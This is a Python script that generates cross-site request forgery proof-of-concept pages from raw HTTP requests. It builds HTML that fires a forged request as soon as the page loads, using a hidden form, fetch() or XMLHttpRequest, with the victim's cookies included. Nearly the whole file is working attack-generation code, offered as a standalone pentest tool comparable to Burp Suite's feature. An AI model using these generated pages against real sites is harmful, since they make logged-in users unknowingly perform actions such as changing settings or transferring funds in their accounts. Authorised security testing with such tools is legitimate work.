#!/usr/bin/env python3
"""
CSRF Proof of Concept Generator

This script generates CSRF proof-of-concept HTML pages from raw HTTP requests,
similar to what tools like Burp Suite provide but as a standalone tool.
"""

import argparse
import re
import html
import json
import sys
from urllib.parse import urlparse

BANNER = """
  _____    _____    _____    ______ 
 / ____|  / ____|  |  __ \\  |  ____|
| |      | (___    | |__) | | |__   
| |       \\___ \\   |  _  /  |  __|  
| |____   ____) |  | | \\ \\  | | 
 \\_____| |_____/   |_|  \\_\\ |_|
"""

USAGE_TEXT = """
Usage examples:
  python3 csrf_poc_generator.py -f request.txt -o poc.html -m form
  python3 csrf_poc_generator.py -m fetch < request.txt
"""


def parse_http_request(request_data):
    """Parse a raw HTTP request into its components."""
    lines = request_data.strip().split('\n')
    
    # Parse request line
    method, path, protocol = lines[0].strip().split(' ', 2)
    
    # Parse headers
    headers = {}
    body_start = 0
    for i, line in enumerate(lines[1:], 1):
        if not line.strip():
            body_start = i + 1
            break
        
        if ':' in line:
            key, value = line.split(':', 1)
            headers[key.strip()] = value.strip()
    
    # Get request body
    body = '\n'.join(lines[body_start:]) if body_start else ''
    
    # Extract host from headers or add default
    host = headers.get('Host', '')
    
    # Reconstruct full URL
    if host:
        # Determine protocol (default to https)
        protocol_scheme = 'https'
        if 'http://' in request_data.lower():
            protocol_scheme = 'http'
        
        full_url = f"{protocol_scheme}://{host}{path}"
    else:
        full_url = path  # No host, just use path
    
    return {
        'method': method,
        'url': full_url,
        'path': path,
        'headers': headers,
        'body': body
    }


def parse_body_parameters(body):
    """Parse body parameters from different formats."""
    params = {}
    
    # Try to parse as URL-encoded form
    if '&' in body and '=' in body:
        for param in body.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                params[key] = value
    
    # Try to parse as JSON
    elif body.strip().startswith('{') and body.strip().endswith('}'):
        try:
            params = json.loads(body)
        except json.JSONDecodeError:
            pass
    
    return params


def generate_form_csrf_poc(request):
    """Generate a HTML form-based CSRF PoC."""
    params = parse_body_parameters(request['body'])
    
    # Create base HTML template
    poc = f"""
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - Form Method</title>
</head>
<body>
    <h1>CSRF PoC - {html.escape(request['method'])} Request</h1>
    <p>This form will be automatically submitted by the victim's browser as a {request['method']} request.</p>
    <form action="{html.escape(request['url'])}" method="{request['method'].lower()}" id="csrf-form">
"""
    
    # Add hidden form fields for parameters
    for key, value in params.items():
        if isinstance(value, (dict, list)):
            # For JSON parameters, just add as a string
            value = json.dumps(value)
        poc += f'        <input type="hidden" name="{html.escape(str(key))}" value="{html.escape(str(value))}" />\n'
    
    # Complete the form
    poc += """    </form>
    <script>
        // Auto-submit the form when the page loads
        window.onload = function() {
            document.getElementById("csrf-form").submit();
        }
    </script>
    <p>If the form is not automatically submitted, click the button below:</p>
    <button type="submit" form="csrf-form">Submit</button>
</body>
</html>
"""
    return poc


def generate_fetch_csrf_poc(request):
    """Generate a JavaScript fetch-based CSRF PoC."""
    headers = {}
    
    # Filter out headers that browsers typically don't allow in fetch requests
    for key, value in request['headers'].items():
        if key.lower() not in ['host', 'content-length', 'connection', 'cookie']:
            headers[key] = value
    
    # Create base HTML template with fetch API
    poc = f"""
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - Fetch Method</title>
</head>
<body>
    <h1>CSRF PoC - {html.escape(request['method'])} Request</h1>
    <p>This page will automatically send a {request['method']} request using the Fetch API.</p>
    <div id="result"></div>
    <script>
        // Auto-execute the request when the page loads
        window.onload = function() {{
            fetch("{html.escape(request['url'])}", {{
                method: "{request['method']}",
                headers: {json.dumps(headers)},
                body: {json.dumps(request['body']) if request['body'] else 'null'},
                credentials: 'include' // Send cookies
            }})
            .then(response => {{
                document.getElementById("result").innerHTML = 
                    "<p>Request sent! Response status: " + response.status + "</p>";
            }})
            .catch(error => {{
                document.getElementById("result").innerHTML = 
                    "<p>Error sending request: " + error.message + "</p>";
            }});
        }}
    </script>
    <button onclick="window.location.reload()">Send Request Again</button>
</body>
</html>
"""
    return poc


def generate_xhr_csrf_poc(request):
    """Generate an XMLHttpRequest-based CSRF PoC."""
    headers = {}
    
    # Filter out headers that browsers typically don't allow
    for key, value in request['headers'].items():
        if key.lower() not in ['host', 'content-length', 'connection', 'cookie']:
            headers[key] = value
    
    # Create base HTML template with XMLHttpRequest
    poc = f"""
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC - XMLHttpRequest Method</title>
</head>
<body>
    <h1>CSRF PoC - {html.escape(request['method'])} Request</h1>
    <p>This page will automatically send a {request['method']} request using XMLHttpRequest.</p>
    <div id="result"></div>
    <script>
        // Auto-execute the request when the page loads
        window.onload = function() {{
            var xhr = new XMLHttpRequest();
            xhr.open("{request['method']}", "{html.escape(request['url'])}", true);
            
            // Set request headers
"""
    
    # Add headers to the XHR request
    for key, value in headers.items():
        poc += f'            xhr.setRequestHeader("{html.escape(key)}", "{html.escape(value)}");\n'
    
    # Complete the XHR script
    poc += f"""
            xhr.withCredentials = true; // Send cookies
            
            xhr.onload = function() {{
                document.getElementById("result").innerHTML = 
                    "<p>Request sent! Response status: " + xhr.status + "</p>";
            }};
            
            xhr.onerror = function() {{
                document.getElementById("result").innerHTML = 
                    "<p>Error sending request.</p>";
            }};
            
            xhr.send({json.dumps(request['body']) if request['body'] else 'null'});
        }}
    </script>
    <button onclick="window.location.reload()">Send Request Again</button>
</body>
</html>
"""
    return poc


def main():
    print(BANNER)
    print("CSRF Proof of Concept Generator\n")
    print(USAGE_TEXT)
    
    parser = argparse.ArgumentParser(description='Generate CSRF Proof-of-Concept from HTTP requests')
    parser.add_argument('-f', '--file', help='File containing the HTTP request')
    parser.add_argument('-o', '--output', help='Output file for the PoC')
    parser.add_argument('-m', '--method', choices=['form', 'fetch', 'xhr'], default='form',
                      help='PoC generation method (default: form)')
    args = parser.parse_args()
    
    # Read request data from file or stdin
    if args.file:
        with open(args.file, 'r') as f:
            request_data = f.read()
    else:
        print("Enter or paste the HTTP request (press Ctrl+D when finished):")
        request_data = sys.stdin.read()
    
    # Parse the request
    request = parse_http_request(request_data)
    
    # Generate PoC based on method
    if args.method == 'form':
        poc = generate_form_csrf_poc(request)
    elif args.method == 'fetch':
        poc = generate_fetch_csrf_poc(request)
    else:  # xhr
        poc = generate_xhr_csrf_poc(request)
    
    # Output the PoC
    if args.output:
        with open(args.output, 'w') as f:
            f.write(poc)
        print(f"PoC written to {args.output}")
    else:
        print(poc)


if __name__ == "__main__":
    main() 